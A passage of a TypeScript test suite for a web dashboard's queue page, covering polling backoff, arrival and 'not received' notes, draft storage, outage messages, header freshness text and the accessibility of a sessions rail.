    const { list, result } = await readOnce(loadedList(), 503, { error: "database_unavailable" });
    assert.deepEqual(list.data?.items.map((item) => item.id), [1]);
    assert.equal(list.status, "ready");
    assert.equal(list.readAt, "2026-11-13T03:10:00.000Z");
    assert.notEqual(list.error, null);
    assert.equal(result.isGood, false);
  });

  test("a good read after a failed one clears the failure", async () => {
    const { list, result } = await readOnce(loadedList({ error: { sentence: "x" } }), 200, { items: [buildItem({ id: 1 })], nextCursor: null });
    assert.equal(list.error, null);
    assert.equal(result.isGood, true);
  });

  test("an arrival is tracked and reported", async () => {
    const answer = { items: [buildItem({ id: 1 }), buildItem({ id: 6 })], nextCursor: null };
    const marked = await readOnce(loadedList({ newIds: [1] }), 200, answer);
    assert.deepEqual(marked.list.newIds, [1, 6]);
    assert.deepEqual(marked.result.arrived.map((item) => item.id), [6]);
  });

  test("an arrival stops being tracked when a read no longer has its row", async () => {
    const { list } = await readOnce(loadedList({ newIds: [1] }), 200, { items: [buildItem({ id: 2 })], nextCursor: null });
    assert.deepEqual(list.newIds, [2]);
  });

  const notes = [
    { name: "one arrival names its kind, its session and its title", arrived: [buildItem({ session: buildSession({ name: "meadow" }) })], expected: "New decision from meadow: Pick the migration order" },
    { name: "a report names itself a report", arrived: [buildItem({ kind: "report", title: "Nightly sweep done", session: buildSession({ name: "meadow" }) })], expected: "New report from meadow: Nightly sweep done" },
    { name: "several arrivals are counted", arrived: [buildItem({ id: 1 }), buildItem({ id: 2 }), buildItem({ id: 3 })], expected: "3 new items" },
  ];
  for (const row of notes) test(`arrival note: ${row.name}`, () => assert.equal(call("getArrivalNoteQ", row.arrived), row.expected));

  // a turn to Not received is said once, on the read that sees it; a turn to Received and a copy first seen already failed are silent
  test("a read reports the copies whose receipt turned to Not received since the last read", () => {
    const order = (id: number, status: string, canResend = false) => buildItem({ id, kind: "message", status, canResend });
    const { turned } = merge(
      [order(1, "answered"), order(2, "delivering"), order(3, "unacked", true), order(4, "answered")],
      [order(1, "unacked", true), order(2, "delivered"), order(3, "unacked", true), order(4, "expired"), order(5, "expired")],
    );
    assert.deepEqual(turned.map((item) => item.id), [1, 4]);
  });

  const turns = [
    { name: "one recipient names its session", turned: [buildItem({ id: 1, kind: "message", status: "unacked", session: buildSession({ name: "meadow" }) })], expected: "⚠ meadow has not received an order" },
    {
      name: "recipients in several sessions are named together",
      turned: [
        buildItem({ id: 1, kind: "message", status: "unacked", session: buildSession({ name: "meadow" }) }),
        buildItem({ id: 2, kind: "message", status: "expired", session: buildSession({ id: "0d3e7a51-2c4f-4b8e-9f61-7a2b5c8d1e30", name: "harbor" }) }),
      ],
      expected: "⚠ meadow and harbor have not received an order",
    },
    { name: "an answer to a decision is named an answer", turned: [buildItem({ id: 1, status: "unacked", session: buildSession({ name: "meadow" }) })], expected: "⚠ meadow has not received an answer" },
  ];
  for (const row of turns) test(`Not received note: ${row.name}`, () => assert.equal(call("getNotReceivedNoteQ", row.turned), row.expected));

  // the list body spans 180–820 on screen; rows are 68 high (spec §4.2)
  const listBody = { top: 180, bottom: 820 };
  const rowAt = (id: number, top: number) => ({ id, top, bottom: top + 68 });
  const offViews = [
    { name: "an arrival's row inside the visible part needs no note", rows: [rowAt(7, 400)], expected: null },
    { name: "an arrival's row cut by an edge still shows, so needs no note", rows: [rowAt(7, 790)], expected: null },
    { name: "an arrival's row under the visible part is one new below", rows: [rowAt(7, 820)], expected: { count: 1, direction: "below", id: 7 } },
    { name: "arrivals' rows over the visible part are counted, and Show goes to the nearest", rows: [rowAt(3, -200), rowAt(4, 112)], expected: { count: 2, direction: "above", id: 4 } },
    { name: "arrivals' rows on both sides name the side below, nearest first", rows: [rowAt(3, 40), rowAt(9, 1200), rowAt(8, 900)], expected: { count: 2, direction: "below", id: 8 } },
    { name: "a list put away by an open sheet has no visible part to leave", body: { top: 0, bottom: 0 }, rows: [rowAt(7, 0)], expected: null },
  ];
  for (const row of offViews) test(`off-view note: ${row.name}`, () => assert.deepEqual(call("getOffViewQ", row.body ?? listBody, row.rows), row.expected));

  // spec §4.4: an arrival is tracked until its row has been in the shown list's visible part
  const seen = [
    { name: "a row inside the visible part has been seen", rows: [rowAt(7, 400)], expected: [7] },
    { name: "a row cut by an edge shows, so has been seen", rows: [rowAt(7, 790), rowAt(8, 140)], expected: [7, 8] },
    { name: "a row wholly past an edge has not been seen", rows: [rowAt(7, 820), rowAt(8, 112)], expected: [] },
    { name: "a list put away by an open sheet shows no row", body: { top: 0, bottom: 0 }, rows: [rowAt(7, 0)], expected: [] },
  ];
  for (const row of seen) test(`arrival seen: ${row.name}`, () => assert.deepEqual(call("getInViewIdsQ", row.body ?? listBody, row.rows), row.expected));

  test("the off-view note says how many arrivals sit on which side, and its Show moves to the nearest", () => {
    const shown: number[] = [];
    const queue = { ...withList(buildQueue(), [buildItem()]), status: "New report from meadow: Nightly sweep done" };
    const tree = render("ListFootQ", { queue, offView: { count: 1, direction: "below", id: 7 }, onShowNew: (id: number) => shown.push(id) });
    assert.match(collectText(tree).replace(/\s+/g, " "), /^New report from meadow: Nightly sweep done 1 new below Show$/);
    for (const button of buttonLabelled(tree, "Show the new item below")) (button.props.onClick as () => void)();
    assert.deepEqual(shown, [7]);
  });

  const footRows = [
    { name: "a line naming an order carries Show, which opens the order view at that order", status: { text: "⚠ meadow has not received an order", orderId: 7 }, opened: [7] },
    { name: "a plain line carries no Show", status: "Marked as read", opened: [] },
  ];
  for (const row of footRows) {
    test(`list status line: ${row.name}`, () => {
      const opened: number[] = [];
      const queue = { ...withList(buildQueue(), [buildItem()]), status: row.status, openOrderRow: (target: { id: number }) => opened.push(target.id) };
      const tree = render("ListFootQ", { queue });
      const [line] = findNodes(tree, (node) => node.props?.role === "status");
      assert.equal(collectText(line as RenderedNode), typeof row.status === "string" ? row.status : row.status.text);
      for (const button of buttonLabelled(tree, "Show")) (button.props.onClick as () => void)();
      assert.deepEqual(opened, row.opened);
    });
  }

  test("a read asked for while one is in flight runs after it", async () => {
    const flight = { current: null as Promise<unknown> | null };
    const started: string[] = [];
    let release: () => void = () => undefined;
    const firstLate = new Promise<void>((resolve) => { release = resolve; });
    const put = screen.getQueuedReadQ as (flight: unknown, start: () => Promise<unknown>) => Promise<unknown>;
    const reads = [
      put(flight, async () => { started.push("action"); await firstLate; return "action"; }),
      put(flight, async () => { started.push("tick"); return "tick"; }),
    ];
    await new Promise((resolve) => setImmediate(resolve));
    const whileFirst = [...started];
    release();
    assert.deepEqual([whileFirst, await Promise.all(reads), started], [["action"], ["action", "tick"], ["action", "tick"]]);
    assert.equal(flight.current, null);
  });

  test("each tick schedules the next once it settles: three failures in a row slow the chain, a good read restores the step", async () => {
    const delays: number[] = [];
    let due: (() => Promise<void>) | null = null;
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub() },
      setTimeout: (run: () => Promise<void>, ms: number) => { delays.push(ms); due = run; return delays.length; },
      clearTimeout: () => undefined,
    })) as ScreenModule;
    const answers = [false, false, false, true];
    const settled: number[] = [];
    (module.createReadClockQ as (tick: () => Promise<boolean | undefined>, onSettle: (fails: number) => void) => unknown)(async () => answers.shift(), (fails) => settled.push(fails));
    for (let index = 0; index < 4; index += 1) await (due as unknown as () => Promise<void>)();
    assert.deepEqual(delays, [15_000, 15_000, 15_000, 60_000, 15_000]);
    assert.deepEqual(settled, [1, 2, 3, 0], "the failures in a row the header line words its interval from");
  });

  test("a tick that throws counts as a failed read and still schedules the next one, which runs", async () => {
    const delays: number[] = [];
    let due: (() => Promise<void>) | null = null;
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub() },
      setTimeout: (run: () => Promise<void>, ms: number) => { delays.push(ms); due = run; return delays.length; },
      clearTimeout: () => undefined,
    })) as ScreenModule;
    const ticks: string[] = [];
    const answers: Array<() => boolean> = [
      () => { ticks.push("throws"); throw new Error("read failed"); },
      () => { ticks.push("throws"); throw new Error("read failed"); },
      () => { ticks.push("throws"); throw new Error("read failed"); },
      () => { ticks.push("lands"); return true; },
    ];
    (module.createReadClockQ as (tick: () => Promise<boolean | undefined>) => unknown)(async () => (answers.shift() as () => boolean)());
    for (let index = 0; index < 4; index += 1) await (due as unknown as () => Promise<void>)().catch(() => undefined);
    assert.deepEqual(ticks, ["throws", "throws", "throws", "lands"]);
    assert.deepEqual(delays, [15_000, 15_000, 15_000, 60_000, 15_000]);
  });

});

describe("drafts kept in session storage", () => {
  // a Map-backed sessionStorage; `failing` makes every call throw as a full or blocked store does
  const buildStorage = (seed: Record<string, string> = {}, failing = false) => {
    const values = new Map(Object.entries(seed));
    const guard = () => { if (failing) throw new Error("QuotaExceededError"); };
    return {
      values,
      getItem: (key: string) => { guard(); return values.get(key) ?? null; },
      setItem: (key: string, value: string) => { guard(); values.set(key, String(value)); },
    };
  };
  const storedShot = { key: "shot-3", id: "9b2f4c1e-7a10-4d3b-8e5f-2c6a1d0b9e47", name: "Pasted image 1.png", bytes: 482_311, status: "stored", src: "/api/queue/owner/images/9b2f4c1e-7a10-4d3b-8e5f-2c6a1d0b9e47", cause: null };

  test("a kept draft holds the picked option, the text and the images the server stores; nothing a reload cannot resume", () => {
    const draft = {
      code: "B",
      text: "Run the shadow migration first",
      error: "✕ Write an order",
      isWaiting: true,
      images: [
        { ...storedShot, file: { size: 482_311 } },
        { key: "shot-4", id: null, name: "Pasted image 2.png", bytes: 120_004, status: "uploading", src: "blob:http://127.0.0.1:16145/1f0e", cause: null },
        { key: "shot-5", id: null, name: "diagram.webp", bytes: 98_101, status: "failed", src: "blob:http://127.0.0.1:16145/2a7c", cause: "outage" },
      ],
    };
    assert.deepEqual(call("getKeptDraftQ", draft), { code: "B", text: "Run the shadow migration first", images: [storedShot] });
  });

  test("an item whose kept draft is empty leaves the store", () => {
    const drafts = { 41: { text: "", images: [], error: null }, 42: { text: "Ship it" }, 43: undefined };
    assert.deepEqual(call("getKeptDraftsQ", drafts), { 42: { text: "Ship it", images: [] } });
  });

  test("what is set in the store is what a reload gets back", () => {
    const storage = buildStorage();
    const drafts = { 42: { code: "A", text: "Ship it", images: [storedShot] } };
    (screen.setStoredQ as (storage: unknown, key: string, value: unknown) => void)(storage, "queue.drafts", drafts);
    assert.deepEqual(getPlain((screen.getStoredQ as (storage: unknown, key: string, fallback: unknown) => unknown)(storage, "queue.drafts", {})), drafts);
  });

  const unreadable = [
    { name: "nothing stored yet", storage: buildStorage() },
    { name: "a value that is not JSON", storage: buildStorage({ "queue.drafts": "{not json" }) },
    { name: "a store that refuses to be read", storage: buildStorage({ "queue.drafts": "{}" }, true) },
    { name: "no store at all", storage: undefined },
  ];
  for (const row of unreadable) {
    test(`a store that cannot give a draft back gives the empty value: ${row.name}`, () => {
      assert.deepEqual(getPlain((screen.getStoredQ as (storage: unknown, key: string, fallback: unknown) => unknown)(row.storage, "queue.drafts", {})), {});
    });
  }
});

describe("one outage reads one way across the page", () => {
  const outages = [
    { name: "no answer at all", answer: { status: 0, data: null, error: new TypeError("Failed to fetch") } },
    { name: "a database outage", answer: { status: 503, data: { error: "database_unavailable" } } },
    { name: "an unknown server error", answer: { status: 500, data: { error: "queue_environment_failure" } } },
  ];
  const others = [
    { name: "an unknown refusal", answer: { status: 415, data: null } },
    { name: "a 2xx answer without the expected list", answer: { status: 200, data: { rows: [] } } },
  ];
  type Answer = { status: number; data: unknown; error?: Error };
  const fetchFor = (answer: Answer) => async () => {
    if (answer.status === 0) throw answer.error;
    return { status: answer.status, json: async () => answer.data };
  };
  const getCard = (answer: Answer) => {
    const failure = call<{ sentence: string; next: string; detail: string }>("getReadFailureQ", answer);
    const [card] = findNodes(render("QueueFailureQ", { failure, onRetry: () => undefined }), (node) => node.props?.atom === "AlertCard");
    return { failure, card };
  };
  const getRegionText = async (answer: Answer) => {
    const module = (await loadScreenModule(QUEUE_SRC, { window: { UI: realUi }, fetch: fetchFor(answer) })) as ScreenModule;
    let region = realUi.INITIAL_REGION_STATE as { error: unknown };
    const setRegion = (next: (prev: unknown) => typeof region) => { region = next(region); };
    await (module.getSessionsQ as (deps: unknown) => Promise<void>)({ profile: null, setRegion, getIds: () => [], setSelectedIds: () => undefined, onDropped: () => undefined });
    const element = realUiReact.createElement(realUi.RegionUnavailable, { source: "the session list", error: region.error });
    return collectText(renderScreen(element) as RenderedNode);
  };

  for (const row of [...outages, ...others]) {
    test(`the list card gives the session region's next step, the raw answer behind Details: ${row.name}`, async () => {
      const { failure, card } = getCard(row.answer);
      const regionText = await getRegionText(row.answer);
      assert.ok(regionText.includes(String(card?.props.body)), `card "${card?.props.body}" | region "${regionText}"`);
      assert.doesNotMatch(`${card?.props.title} ${card?.props.body}`, /HTTP|\d{3}|_/);
      assert.equal(card?.props.details, failure.detail);
    });
  }

  for (const row of outages) {
    test(`an owner action on the same outage gives the card's next step: ${row.name}`, () => {
      const { failure } = getCard(row.answer);
      assert.equal(call("getActionErrorQ", row.answer), failure.next);
    });
  }

  // action lines carry no Details → an unanswered request in any browser wording reads as the server not answering
  test("an owner action on an unanswered request in unrecognised browser wording names the server, never Details", () => {
    const answer = { status: 0, data: null, error: new TypeError("The network connection was lost.") };
    const { next } = getCard(outages[0].answer).failure;
    const line = call<string>("getActionErrorQ", answer);
    assert.equal(line, next);
    assert.doesNotMatch(line, /Details/);
  });

  test("a database outage names the database on the card and in the region", async () => {
    const answer = { status: 503, data: { error: "database_unavailable" } };
    assert.match(String(getCard(answer).card?.props.body), /database/);
    assert.match(await getRegionText(answer), /database/);
  });

});

describe("page header freshness", () => {
  const readAt = () => new Date().toISOString();
  const list = (overrides: Record<string, unknown> = {}) => ({ status: "ready", data: { items: [] }, error: null, readAt: readAt(), ...overrides });
  const getHeader = (queue: Record<string, unknown>) => {
    const [header] = findNodes(render("QueueHeaderQ", { queue: { ...buildQueue().queue, ...queue } }), (node) => node.props?.atom === "PageHeader");
    const freshness = header?.props.freshness as { props: Record<string, unknown> };
    const line = renderScreen(freshness) as RenderedNode;
    const stamp = collectText(line).replace(/\s+/g, " ");
    const regions = findNodes(line, (node) => node.props?.role === "status");
    return { stamp, header, regions: regions.map((node) => [collectText(node).replace(/\s+/g, " "), node.props.title]) };
  };

  // the freshness slot holds the page's own cadence; only a failed list read with rows on screen replaces it
  const rows = [
    { name: "a failed list read with rows loaded says the page is not updated, when it last read and when it tries again", queue: { list: list({ data: { items: [] }, readAt: "2026-11-13T12:29:00.000Z", error: { detail: "HTTP 500" } }), failedChecks: 1 }, stamp: /^⚠ Not updated · last read 21:29 · trying again every 15s$/ },
    { name: "three failed checks in a row say the slower step", queue: { list: list({ data: { items: [] }, readAt: "2026-11-13T12:29:00.000Z", error: { detail: "HTTP 500" } }), failedChecks: 3 }, stamp: /^⚠ Not updated · last read 21:29 · trying again every 60s$/ },
    { name: "a landed read shows the page's cadence", queue: { list: list() }, stamp: /^Checks every 15s$/ },
    { name: "a failed list read says so beside an open stream too", queue: { list: list({ data: { items: [] }, readAt: "2026-11-13T12:29:00.000Z", error: { detail: "HTTP 500" } }), failedChecks: 1, isStreamOpen: true }, stamp: /^⚠ Not updated · last read 21:29 · trying again every 15s$/ },
  ];
  for (const row of rows) {
    test(row.name, () => {
      assert.match(getHeader(row.queue).stamp.trim(), row.stamp);
    });
  }

  // spec §3.1: the page checks by itself on its own cadence (POLL_Q) and after each owner act → a manual read has nothing to add
  test("the header holds the status line and no Refresh, a read in flight included", () => {
    const { header } = getHeader({ list: list({ status: "loading" }) });
    assert.deepEqual([header?.props.freshness === undefined, header?.props.refresh, header?.props.actions, header?.props.primary], [false, undefined, undefined, undefined]);
  });

  // spec §3.1: one status region in both forms, so a turn to failed and back is said once; its title carries the last read
  const lines = [
    { name: "the cadence line", list: list({ readAt: "2026-11-13T12:30:15.000Z" }) },
    { name: "the failed-check line", list: list({ readAt: "2026-11-13T12:30:15.000Z", error: { detail: "HTTP 500" } }) },
  ];
  for (const row of lines) {
    test(`${row.name} is a status region whose title names the last read`, () => {
      const { stamp, regions } = getHeader({ list: row.list, failedChecks: 1 });
      assert.deepEqual(regions, [[stamp, `Last read ${(realUi.formatKstFull as (iso: string) => string)("2026-11-13T12:30:15.000Z")}`]]);
    });
  }

  // the checks go on beside the stream for what no change is sent for → the title says so
  test("beside an open stream the line's title names the last read and the cadence that goes on", () => {
    const { regions } = getHeader({ list: list({ readAt: "2026-11-13T12:30:15.000Z" }), isStreamOpen: true });
    assert.deepEqual(regions, [["Shows changes at once", `Last read ${(realUi.formatKstFull as (iso: string) => string)("2026-11-13T12:30:15.000Z")} · also checks every 15s`]]);
  });
});

const ENDED_ID = "3d8a5f20-7c41-4b9e-8e2d-5a1c6b0f9e37";
const REPLACED_ID = "c41e9b07-2f6d-4a83-9b15-7e0d3c8a2f64";
const OTHER_RAIL_ID = "8e2b4f61-0d3a-4c97-b5e8-1f6a9c2d7b30";

function buildSessionRow(overrides: Record<string, unknown> = {}) {
  const id = String(overrides.id ?? SESSION_ID);
  return withKey({
    id,
    sessionIdPrefix: id.slice(0, 8),
    name: "nightly-docs-sweep",
    isNameRegistered: true,
    profileLabel: "work-dev",
    cwd: "/Users/owner/Desktop/git/glass-atrium",
    cwdTail: "git/glass-atrium",
    state: "live",
    exitReason: null,
    isWaiting: true,
    lastActivityAt: "2026-11-12T03:41:09.336Z",
    count: { awaiting: 1, inDelivery: 0 },
    markerSetAt: null,
    isSelectable: true,
    ...overrides,
  });
}

const SESSION_ROWS = [
  buildSessionRow(),
  buildSessionRow({ id: ENDED_ID, name: "atrium-hooks", isNameRegistered: false, state: "exited", exitReason: "ended" }),
  buildSessionRow({ id: REPLACED_ID, state: "exited", exitReason: "replaced", isSelectable: false }),
];

function buildSessions(overrides: Record<string, unknown> = {}) {
  return {
    region: { status: "ready", data: { sessions: SESSION_ROWS, hasMore: false }, error: null, busy: false },
    read: () => undefined,
    selectedIds: [],
    toggle: () => undefined,
    clear: () => undefined,
    isEndedShown: false,
    setEndedShown: () => undefined,
    ...overrides,
  };
}

// Orders as useOrdersQ hands it to the desk
function buildOrders(overrides: Record<string, unknown> = {}) {
  return {
    focus: () => undefined, aim: null, aimAt: () => undefined, clearAim: () => undefined, showEarlier: () => undefined, resend: () => undefined,
    thread: { status: "ready", items: [], nextCursor: null, error: null },
    composer: { text: "", isBusy: false, error: null }, setText: () => undefined, setImages: () => undefined, send: () => undefined, read: () => undefined, ...overrides,
  };
}

// the order view with its slots, the rail's ticks beside it
function renderOrders(orders: Record<string, unknown>, sessions: Record<string, unknown> = {}): RenderedNode {
  const { queue } = buildQueue({ sessions: buildSessions(sessions), orders: buildOrders(orders) });
  return renderCard("OrdersViewQ", { queue: withList(queue, []) });
}

// a Card atom's slots ride its props → rendered beside its body, so one tree holds the whole card
function renderCard(name: string, props: unknown): RenderedNode {
  const tree = render(name, props);
  const [card] = findNodes(tree, (node) => node.props?.atom === "Card");
  const slots = ["title", "sub", "right", "bar", "foot"].map((key) => renderScreen(card?.props[key])).filter((node): node is RenderedNode => node !== null && typeof node !== "string");
  return { type: "Fragment", props: {}, children: [tree, ...slots] } as RenderedNode;
}

// the rail as the desk renders it: the page's scope, ticks and list
function renderRail(sessions: Record<string, unknown> = {}) {
  const { queue } = buildQueue({ sessions: buildSessions(sessions) });
  return { tree: renderCard("SessionsRegionQ", { queue: withList(queue, []) }) };
}

const railRowOf = (tree: RenderedNode, id: string) => findNodes(tree, (node) => node.props?.["data-session"] === id)[0] as RenderedNode;

// one "?" of the page heads the rail in every state, the statement behind it → not printed, and no bar stands empty under the head
const RAIL_STATEMENT = "Session names are written by the sessions themselves and are not verified. Only the id identifies a session.";
describe("the rail's statement on names", () => {
  const regions = [
    { name: "while the rail loads", region: { status: "loading", data: null, error: null, busy: false } },
    { name: "while the rail cannot be read", region: { status: "error", data: null, error: { sentence: "The list could not be read.", next: "Retry.", detail: "503" }, busy: false } },
    { name: "with no session", region: { status: "ready", data: { sessions: [], hasMore: false }, error: null, busy: false } },
    { name: "with sessions and Ended closed", region: buildSessions().region },
  ];
  for (const row of regions) {
    test(`behind the ? in the rail's head stands that names are the sessions' own unverified writing and only the id identifies a session, ${row.name}`, () => {
      const { queue } = buildQueue({ sessions: buildSessions({ region: row.region }) });
      const [card] = findNodes(render("SessionsRegionQ", { queue: withList(queue, []) }), (node) => node.props?.atom === "Card");
      const head = renderScreen(card?.props.right) as RenderedNode;
      const concealed = findNodes(head, (node) => ["aria-hidden", "hidden"].some((key) => node.props?.[key] !== undefined));
      assert.deepEqual([getHints(head), collectText(head), concealed.length, card?.props.bar], [[RAIL_STATEMENT], RAIL_STATEMENT, 0, undefined]);
    });
  }
});

// every sheet states once, behind the "?" in its head, that names are unverified: its foot or body may draw the session's name away from the head's mark
const SHORT_STATEMENT = "Names are self-written and unverified. Only the id identifies a session.";
describe("the phone list's statement on names", () => {
  const views = [
    { name: "on the list", queue: { view: "list" }, hints: [SHORT_STATEMENT] },
    { name: "on Sessions", queue: { view: "sessions" }, hints: [] },
    { name: "on Orders", queue: { view: "orders" }, hints: [] },
    { name: "with a sheet in the list's place", queue: { view: "list", sheet: { kind: "item", id: 41, item: buildItem() } }, hints: [] },
  ];
  for (const row of views) {
    test(`${row.name} the page's header holds ${row.hints.length === 1 ? "the ? that says it" : "no ?, the view's own head has one"}`, () => {
      const [header] = findNodes(render("QueueHeaderQ", { queue: buildQueue(row.queue).queue }), (node) => node.props?.atom === "PageHeader");
      const status = header?.props.status;
      assert.deepEqual(status ? getHints(renderScreen(status as never) as RenderedNode) : [], row.hints);
    });
  }

  // the list head's width is the scope words', the account's and Orders'
  test("the list's own head holds no ?", () => {
    const { queue } = buildQueue({ filter: { profile: null }, setFilter: () => undefined, setView: () => undefined });
    const tree = render("ListHeadEndQ", { queue, items: [] });
    assert.deepEqual([getHints(tree), buttonLabelled(tree, "Orders").length], [[], 1]);
  });
});

describe("the sheet's statement on names", () => {
  const relaySender = withSenderKey({ sessionIdPrefix: "9d2f4c10", profileLabel: "work", selfDeclaredName: "harbor", cwdTail: "git/harbor" });
  const rows = [
    { name: "an open decision", item: buildItem(), isDone: false },
    { name: "a relay to its recipient", item: buildItem({ kind: "relay", status: "answered", options: [], sendId: "relay-send-7", relay: { hop: 0, parent: null, sender: relaySender, fetchedAt: null, redaction: null, lapsedAt: null } }), isDone: false },
    { name: "an answered decision its live session gets at its next turn", item: buildItem({ status: "answered", answeredAt: "2026-11-10T06:20:00.000Z", answer: { code: "R2", text: null }, session: buildSession({ state: "live" }) }), isDone: false },
    { name: "a decision under a Done band", item: buildItem({ status: "answered", answeredAt: "2026-11-10T06:20:00.000Z", answer: { code: "R2", text: null } }), isDone: true },
  ];
  for (const row of rows) {
    test(`${row.name} states it once, behind the ? in the sheet's head, with no line of it in the sheet`, () => {
      const tree = renderSheet({ item: row.item, queue: buildQueue().queue, isDone: row.isDone });
      const [head] = byClass(tree, "card-head");
      assert.deepEqual(
        { hints: getHints(head as RenderedNode), said: collectText(tree).split(SHORT_STATEMENT).length - 1, bars: byClass(tree, "card-bar").length },
        { hints: [SHORT_STATEMENT], said: 1, bars: 0 },
      );
    });
  }
});

describe("sessions rail rows", () => {
  test("a row shows the registered name, and a nameless row shows its start-directory name marked as such", () => {
    const { tree } = renderRail({ isEndedShown: true });
    const named = collectText(railRowOf(tree, SESSION_ID));
    const nameless = collectText(railRowOf(tree, ENDED_ID));
    assert.ok(named.includes("nightly-docs-sweep") && !named.includes("start directory"), named);
    assert.ok(nameless.includes("atrium-hooks") && nameless.includes("start directory"), nameless);
  });

  test("two shown rows sharing a name show their id prefixes, and a unique name shows none", () => {
    const rows = [buildSessionRow(), buildSessionRow({ id: ENDED_ID, sessionIdPrefix: "4c0e19aa" }), buildSessionRow({ id: REPLACED_ID, name: "harbor" })];
    const { tree } = renderRail({ region: { status: "ready", data: { sessions: rows, hasMore: false }, error: null, busy: false } });
    const prefixes = (id: string) => findNodes(railRowOf(tree, id), (node) => node.props?.atom === "MachineString").length;
    assert.deepEqual([prefixes(SESSION_ID), prefixes(ENDED_ID), prefixes(REPLACED_ID)], [1, 1, 0]);
  });

  // spec §9.1 → per state, the first matching row: the tag in the tag column, its spoken word, and the hover line
  const railStates = [
    { name: "something not received leads, live or not", row: { state: "stale", isWaiting: false }, notReceived: 2, tag: "warn", word: "2 not received", hover: /^2 not received\. Resend them under the order\.$/ },
    { name: "an unreachable session says since when, listening or not", row: { state: "stale", isWaiting: false }, notReceived: 0, tag: "warn", word: "Not reachable", hover: /^Not reachable since .+ ago\. Orders wait for it\.$/ },
    { name: "a live session that does not listen gets the pause mark and the fix", row: { state: "live", isWaiting: false, count: { awaiting: 0, inDelivery: 1 } }, notReceived: 0, tag: "pause", word: "Next turn", hover: /^Next turn: orders reach it then\. Restart it to deliver now\.$/ },
    { name: "a live session with orders on the way counts them after its activity", row: { state: "live", count: { awaiting: 0, inDelivery: 1 } }, notReceived: 0, hover: /^Live · active .+ ago · 1 in delivery$/ },
    { name: "a live session with nothing on the way gives its last activity", row: { state: "live" }, notReceived: 0, hover: /^Live · active .+ ago$/ },
    { name: "an automatic resume not yet registered says so", row: { state: "exited", exitReason: "ended", markerSetAt: "2026-11-12T12:20:11.204Z" }, notReceived: 0, hover: /^Resume not yet registered\.$/ },
    { name: "a session that takes no message says it takes no orders", row: { state: "exited", exitReason: "replaced", isSelectable: false }, notReceived: 0, hover: /^Replaced: it takes no orders\.$/ },
    { name: "an ended session says when, in its exit words", row: { state: "exited", exitReason: "dead" }, notReceived: 0, hover: /^Ended .+ ago · process gone$/ },
  ];
  for (const row of railStates) {
    test(`rail state: ${row.name}`, () => {
      const state = call<{ tag?: string; word?: string; hover: string }>("getRailStateQ", buildSessionRow(row.row), row.notReceived);
      assert.deepEqual([state.tag, state.word], [row.tag, row.word]);
      assert.match(state.hover, row.hover);
    });
  }

  // spec §9.1: screen readers hear the hover line after the name → the box's description, reached with the box by keyboard
  test("a rail row's box is named Select and its session alone, and describes the row by its hover line, then the tick hint", () => {
    const rows = [buildSessionRow({ isWaiting: false }), buildSessionRow({ id: OTHER_RAIL_ID, name: "meadow" })];
    const { tree } = renderRail({ region: { status: "ready", data: { sessions: rows, hasMore: false }, error: null, busy: false } });
    const boxOf = (id: string) => findNodes(railRowOf(tree, id), (node) => node.type === "input")[0] as RenderedNode;
    const [lineId, hintId] = String(boxOf(SESSION_ID).props["aria-describedby"]).split(" ");
    const [line] = findNodes(tree, (node) => node.props?.id === lineId);
    assert.deepEqual([boxOf(SESSION_ID).props["aria-label"], boxOf(OTHER_RAIL_ID).props["aria-label"], hintId], ["Select nightly-docs-sweep", "Select meadow", "queue-rail-hint"]);
    assert.ok(collectText(line as RenderedNode).startsWith("Next turn: orders reach it then. Restart it to deliver now."), collectText(line as RenderedNode));
    assert.ok(String(railRowOf(tree, SESSION_ID).props.title).startsWith("Next turn: orders reach it then. Restart it to deliver now.\nwork-dev · "));
  });

  // spec §9.1: the tag is a bare mark, named for assistive technology by its word; a row holds no word Live and no badge but its count
  test("a not-listening rail row draws the bare pause mark named Next turn in its tag column, and no word Live or badge besides its count", () => {
    const rows = [buildSessionRow({ isWaiting: false, count: { awaiting: 2, inDelivery: 0 } })];
    const { tree } = renderRail({ region: { status: "ready", data: { sessions: rows, hasMore: false }, error: null, busy: false } });
    const row = railRowOf(tree, SESSION_ID);
    const [tag] = findNodes(row, (node) => String(node.props?.className ?? "").startsWith("queue-rail-tag"));
    const [mark] = findNodes(tag as RenderedNode, (node) => node.props?.role === "img");
    const badges = findNodes(row, (node) => node.props?.atom === "Badge").map((node) => [node.props.role, node.props.fill]);
    assert.deepEqual([mark?.props["aria-label"], findNodes(mark as RenderedNode, (node) => node.type === "svg").length], ["Next turn", 1]);
    assert.deepEqual(badges, [["count", "tag"]]);
    assert.ok(!/\bLive\b/.test(collectText(row)), collectText(row));
  });

  test("a row that takes no message has no checkbox, and every other row's box is named Select and its session", () => {
    const { tree } = renderRail({ isEndedShown: true });
    const boxOf = (id: string) => findNodes(railRowOf(tree, id), (node) => node.type === "input" && node.props.type === "checkbox")[0];
    assert.equal(boxOf(SESSION_ID)?.props["aria-label"], "Select nightly-docs-sweep");
    assert.equal(boxOf(REPLACED_ID), undefined);
  });

  // spec §9.1: one control per row — the row is its checkbox's label, so a press anywhere on it ticks; a row that takes no message is no control
  test("a row is its checkbox's label and holds no button, and a row that takes no message is no label", () => {
    const { tree } = renderRail({ isEndedShown: true });
    const controls = (id: string) => findNodes(railRowOf(tree, id), (node) => node.type === "button" || node.type === "input").map((node) => node.type);
    assert.deepEqual([railRowOf(tree, SESSION_ID).type, controls(SESSION_ID)], ["label", ["input"]]);
    assert.deepEqual([railRowOf(tree, REPLACED_ID).type, controls(REPLACED_ID)], ["div", []]);
  });

  // spec §9.1: box · state mark · name · tag · count from the row's start; a row that takes no message has no box, the rest in place
  test("a row reads its box, its state mark, its name, its tag and its count from the start, and a row that takes no message starts at its mark", () => {
    const rows = [buildSessionRow({ state: "live", isWaiting: false, count: { awaiting: 2, inDelivery: 0 } }), buildSessionRow({ id: REPLACED_ID, name: "harbor", isSelectable: false, count: { awaiting: 3, inDelivery: 0 } })];
    const { tree } = renderRail({ isEndedShown: true, region: { status: "ready", data: { sessions: rows, hasMore: false }, error: null, busy: false } });
    const slots = (id: string) => findNodes(railRowOf(tree, id), (node) => /^queue-rail-(box|mark|name|tag|count)(\s|$)/.test(String(node.props?.className ?? "")))
      .map((node) => String(node.props.className).split(" ")[0]);
    assert.deepEqual([slots(SESSION_ID), slots(REPLACED_ID)], [["queue-rail-box", "queue-rail-mark", "queue-rail-name", "queue-rail-tag", "queue-rail-count"], ["queue-rail-mark", "queue-rail-name", "queue-rail-count"]]);
  });

